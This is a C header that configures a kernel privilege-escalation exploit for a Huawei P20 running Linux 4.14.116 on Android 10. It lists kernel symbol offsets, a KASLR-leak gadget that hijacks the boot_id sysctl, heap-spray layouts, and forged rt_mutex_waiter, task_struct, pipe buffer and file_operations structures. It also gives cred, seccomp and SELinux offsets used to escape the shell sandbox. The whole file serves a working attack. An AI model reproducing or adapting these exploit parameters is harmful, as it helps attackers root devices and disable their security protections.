#ifndef TARGET_H
#define TARGET_H

/*
 * Target: Huawei P20 EML-AL00, Kirin 970 (hi3660/hi3670), Linux 4.14.116
 *   EMUI 10.0.0.176(C00E175R1P4), Android 10 (API 29), patch 2020-07-01
 *   bootloader locked, SELinux enforcing, unprivileged context uid=2000 u:r:shell:s0
 *
 * Provenance: NOT copied from the 4.19 oplus target. Every value below comes
 * from an out-of-band build of the matching kernel source
 * (Aeweadserr/HUAWEI_kirin970_kernel_4.14_KSU, CI run 48795143504):
 *   - artifacts/System.map                  -> symbol addresses [A]
 *   - artifacts/vmlinux (DWARF, pyelftools) -> struct layouts    [B]
 *   - artifacts/vmlinux .rela.dyn           -> slide gadget slots [B]
 *   - drivers/char/random.c, fs/configfs/file.c, fs/pipe.c,
 *     arch/arm64/include/asm/{memory.h,thread_info.h},
 *     drivers/staging/android/ashmem.c      -> version semantics  [C]
 *   - [D] = assumption, must be confirmed at runtime
 *
 * On-device /proc/kallsyms, /proc/cmdline, kptr_restrict, dmesg and
 * /sys/fs/pstore are all denied to the shell uid, which is why the KASLR
 * slide must come from the boot_id pselect gadget (values are real now).
 */

#define BUILD_VARIANT_LABEL "huawei_p20_kirin970_4.14.116_a10"
#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT "HUAWEI/EML-AL00/HWEML:10/HUAWEIEML-AL00/10.0.0.176C00:user/release-keys"
#endif

/* ---------------- address space ---------------- [A/B/C] */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL          /* [A] _text */
#define P0_PAGE_OFFSET 0xffffff8000000000ULL            /* [C] 39-bit VA (CONFIG_ARM64_VA_BITS_39) */
#define P0_PHYS_OFFSET 0x0000000000000000ULL            /* [C] Kirin DRAM at 0x0 (memory@0 / HISI_RESERVED_KERNEL_CAN_RUN_BASE=0) */
#define P0_KERNEL_PHYS_LOAD 0x0000000000080000ULL       /* [B] Image header text_offset=0x80000 */
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffffc000000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffffc000000000ULL            /* [C] PAGE_OFFSET + 2^(VA_BITS-1) */
/* VMEMMAP_SIZE = 1 << (39 - 12 - 1 + STRUCT_PAGE_MAX_SHIFT=6) = 4 GiB */
#define VMEMMAP_START 0xffffffbf00000000ULL             /* [C] PAGE_OFFSET - VMEMMAP_SIZE (NOT the 4.19 0xffffffbc..) */

#define PSELECT_WAITER_WORD_SHIFT 1                     /* [D] stack-frame tuning, confirm at runtime */
/* [D] P0_DATA_ALIAS_CONST assumes the kernel image sits at phys 0x80000.
 * CONFIG_RANDOMIZE_BASE=y on this target: if the bootloader randomizes the
 * physical load as well as the virtual base, the P0 constants need an extra
 * physical delta. Only a device-side run can confirm this. */

/* ---------------- adaptation switches ----------------
 * 4.14 configfs has no read_iter/write_iter: configfs_read_file and
 * configfs_write_bin_file occupy .read/.write directly, so the "4.19 style"
 * fake fops table is the correct one here too. */
/* Linux 4.14 union futex_key.both is { unsigned long word; void *ptr;
 * int offset; } (word/address FIRST, then mm pointer). 4.19-vendor/6.x
 * kernels use { u64 ptr; unsigned long word; int offset; }. The exploit's
 * KernelSnitch jhash2 model must use the 4.14 word order, otherwise every
 * hash bucket is wrong and the mm_struct bruteforce can never succeed. */
#define FUTEX_KEY_4_14_LAYOUT 1
#define CFGOPS_4_19_STYLE 1
/* 4.14 kmalloc_caches[] is a flat 14-entry array (no KMALLOC_CGROUP_TYPE). */
#define KMALLOC_419 1
#define KMALLOC_PIPE_INDEX 10      /* alloc_pipe_info(): 0xb8 + 16*0x28 = 824B -> kmalloc-1024 */
#define KMALLOC_PIPE_OBJ_SIZE 0x400
#define KMALLOC_CACHE_TYPES 1      /* 4.14: kmalloc_caches[KMALLOC_SHIFT_HIGH+1] only */
/* 4.14 ashmem: #define ASHMEM_NAME_PREFIX "dev/ashmem/" (11 bytes). */
#define ASHMEM_NAME_PREFIX_LEN 11
#define ASHMEM_PREFIX_COUNT 0      /* unused when CFGOPS_4_19_STYLE is set */
/* sizeof(struct mm_struct) from DWARF = 952 (0x3b8), but SLUB reports
 * objsize 960 (0x3c0, cacheline-aligned), objperslab 34, pagesperslab 8
 * (order 3) in /proc/slabinfo on the live P20. The bruteforce candidate
 * stride must be the aligned object size, not the raw struct size. */
#define MM_STRUCT_SZ 0x3c0

/* ---------------- symbol offsets (off = sym - KIMAGE_TEXT_BASE) ---------------- [A] */
#define ASHMEM_MISC_FOPS_OFF 0x022b4818ULL              /* ashmem_misc 0x22b4808 + miscdevice.fops 0x10 */
#define ASHMEM_FOPS_OFF 0x014b0c40ULL
#define ASHMEM_IOCTL_OFF 0x00a091e4ULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x00a09a0cULL
#define ASHMEM_MMAP_OFF 0x00a09a58ULL
#define ASHMEM_OPEN_OFF 0x00a09b7cULL
#define ASHMEM_RELEASE_OFF 0x00a09c00ULL
/* 4.14 ashmem has NO ashmem_show_fdinfo (and ashmem_fops+0xd0 is zero).
 * Use the real .read_iter pointer (ashmem_read_iter) as the 5th KASLR
 * validation anchor, and point FOPS_SHOW_FDINFO_OFF at that same slot.
 * .read_iter is not used on the fake table's read/write path. */
#define ASHMEM_READ_ITER_OFF 0x00a09130ULL
#define ASHMEM_SHOW_FDINFO_OFF ASHMEM_READ_ITER_OFF
#define CONFIGFS_READ_ITER_OFF 0x0027a96cULL            /* configfs_read_file */
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x0027ada0ULL       /* configfs_write_bin_file */
#define COPY_SPLICE_READ_OFF 0x0021ba08ULL              /* generic_file_splice_read */
#define NOOP_LLSEEK_OFF 0x001dccb0ULL
#define INIT_TASK_OFF 0x020055c0ULL
#define INIT_UTS_NS_OFF 0x02005378ULL
#define EMPTY_ZERO_PAGE_OFF 0x0241a000ULL
#define ROOT_TASK_GROUP_OFF 0x024209c0ULL
/* 4.14 has no selinux_state struct; plain int selinux_enforcing (BSS). */
#define SELINUX_ENFORCING_OFF 0x02554050ULL
#define SECURITY_HOOK_HEADS_OFF 0x013b0540ULL
#define KMALLOC_CACHES_OFF 0x0252ea68ULL
#define ANON_PIPE_BUF_OPS_OFF 0x013d4440ULL

#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_UTS_NS (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define EMPTY_ZERO_PAGE (KIMAGE_TEXT_BASE + EMPTY_ZERO_PAGE_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)

/* ---------------- KASLR-leak (slide) gadget ----------------
 * Real values for this build (no placeholders).
 *   loggers                 0xffffff800a0795a8 (off 0x1ff95a8)
 *   nfulnl_logger           0xffffff800a079688 (off 0x1ff9688)
 *   loggers[0][1]           = loggers + 8 = nfulnl_logger - 0xd8
 *                            -> contains &nfulnl_logger (slid kernel ptr)
 *   random_table            0xffffff800a2d1b48 (off 0x2251b48)
 *   random_table[5].data    0xffffff800a2d1c90 (off 0x2251c90, .rela.dyn
 *                            R_AARCH64_RELATIVE addend = sysctl_bootid)
 *   random_table[5].proc_handler 0xa2d1ca8 -> proc_do_uuid (RELA-verified)
 *   ashmem_misc.fops 0xa334818 -> ashmem_fops (RELA-verified)
 *   sysctl_bootid           0xffffff800a68e22c (off 0x260e22c)
 * Overwriting random_table[5].data with &loggers[0][1] makes
 * /proc/sys/kernel/random/boot_id emit the slid &nfulnl_logger. */
#define SLIDE_NFULNL_LOGGER_OFF 0x01ff9688ULL
#define SLIDE_SYSCTL_BOOTID_OFF 0x0260e22cULL
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_LOGGERS_0_1_OFF 0x01ff95b0ULL
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x02251c90ULL
#define SLIDE_WONLY_BOOTID 1                            /* [D] confirm */

#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/* ---------------- exploit-internal spray layout (target-independent) ---------------- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---------------- rt_mutex_waiter (4.14 form) ---------------- [B]
 * {tree_entry@0, pi_tree_entry@0x18, task@0x30, lock@0x38,
 *  prio@0x40, deadline@0x48}, size 0x50. No wake_state / ww_ctx.
 * Identical to the 4.19 oplus form - this is the CVE's stable part. */
#define WAITER_LOCAL_OFF 0x80
#define WAITER_TREE_ENTRY_OFF 0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_PRIO_OFF 0x40
#define WAITER_DEADLINE_OFF 0x48

#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* ---------------- task_struct (4.14.116, size 0xf40) ---------------- [B] */
#define FAKE_TASK_USAGE_OFF 0x30
#define FAKE_TASK_PRIO_OFF 0x100
#define FAKE_TASK_NORMAL_PRIO_OFF 0x108
#define FAKE_TASK_TASK_GROUP_OFF 0x3d0                  /* sched_task_group */
#define FAKE_TASK_PI_LOCK_OFF 0x8f8
#define FAKE_TASK_PI_WAITERS_OFF 0x918
#define FAKE_TASK_PI_TOP_TASK_OFF 0x928
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x930

#define TASK_PI_LOCK_OFF 0x8f8
#define TASK_PI_WAITERS_OFF 0x918
#define TASK_PI_TOP_TASK_OFF 0x928
#define TASK_PI_BLOCKED_ON_OFF 0x930

#define MM_OWNER_OFF 0x360                              /* mm_struct.owner (mm_struct size 952) */
#define TASK_PID_OFF 0x650
#define TASK_TGID_OFF 0x654
#define TASK_REAL_PARENT_OFF 0x660
#define TASK_ATOMIC_FLAGS_OFF 0x618
#define TASK_REAL_CRED_OFF 0x810
#define TASK_CRED_OFF 0x818
#define TASK_COMM_OFF 0x820
#define TASK_TASKS_OFF 0x550
#define TASK_THREAD_GROUP_OFF 0x700
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF 0x8c8

/* ---------------- configfs_buffer (fs/configfs/file.c, size 0x78) ---------------- [B/C]
 * count@0, pos@8, page@0x10, ops@0x18, mutex@0x20, needs_read_fill@0x60,
 * read_in_progress@0x64, write_in_progress@0x65, bin_buffer@0x68,
 * bin_buffer_size@0x70. No cb_max_size on 4.14 - use 0x74 (pad, zeroed). */
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 96
#define CFG_BIN_BUFFER_OFF 104
#define CFG_BIN_BUFFER_SIZE_OFF 112
#define CFG_CB_MAX_SIZE_OFF 116

/* ---------------- cred / seccomp / selinux ---------------- [B]
 * cred layout is identical to the 4.19 template. */
#define CRED_UID_OFF 4
#define CRED_SECUREBITS_OFF 36
#define CRED_CAPS_OFF 40                                /* cap_inheritable */
#define CRED_SECURITY_OFF 120                           /* 0x78 */
#define SELINUX_CRED_BLOB_OFF 0                         /* direct task_security_struct* */
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11                              /* [C] arch/arm64/include/asm/thread_info.h */
#define PFA_NO_NEW_PRIVS_BIT 0                          /* [C] include/linux/sched.h */

/* ---------------- struct page (size 0x40) ---------------- [B] */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x20               /* lru union */
#define STRUCT_SLAB_CACHE_OFF 0x30                      /* private union */
/* 4.14 has no page_type field; pipe.c only reads this for diagnostics. */
#define STRUCT_PAGE_TYPE_OFF 0x30

/* ---------------- pipe (legacy pre-5.8 ring) ---------------- [B/C]
 * pipe_inode_info size 0xb8, bufs@0xa8; 16 x pipe_buffer(0x28) inline. */
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 16                            /* PIPE_DEF_BUFFERS */
/* There is NO PIPE_BUF_FLAG_CAN_MERGE on 4.14 (LSB=LRU 0x01, ATOMIC 0x02,
 * GIFT 0x04, PACKET 0x08). pipe_write() merges when buf->ops->can_merge is
 * true, and anon_pipe_buf_ops.can_merge = 1. Forge buffers with flags = 0. */
#define PIPE_BUF_FLAG_CAN_MERGE 0x00
#define PIPE_INODE_INFO_STRUCT_SIZE 0xb8
#define PIPE_INODE_INFO_SIZE 0xb8
#define PIPE_NRBUFS_OFF 0x68
#define PIPE_CURBUF_OFF 0x6c
#define PIPE_BUFFERS_OFF 0x70
#define PIPE_READERS_OFF 0x74
#define PIPE_WRITERS_OFF 0x78
#define PIPE_FILES_OFF 0x7c
#define PIPE_TMP_PAGE_OFF 0x90
#define PIPE_BUFS_OFF 0xa8
#define PIPE_USER_OFF 0xb0

/* ---------------- file_operations (size 0xf0) ---------------- [B]
 * 4.14 is one slot shorter than the 4.19 oplus target before .open/.release:
 * open 0x60, release 0x70, splice_read 0xb8, show_fdinfo 0xd0. */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x60
#define FOPS_RELEASE_OFF 0x70
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0x20                      /* substituted: ashmem_read_iter anchor */

#endif
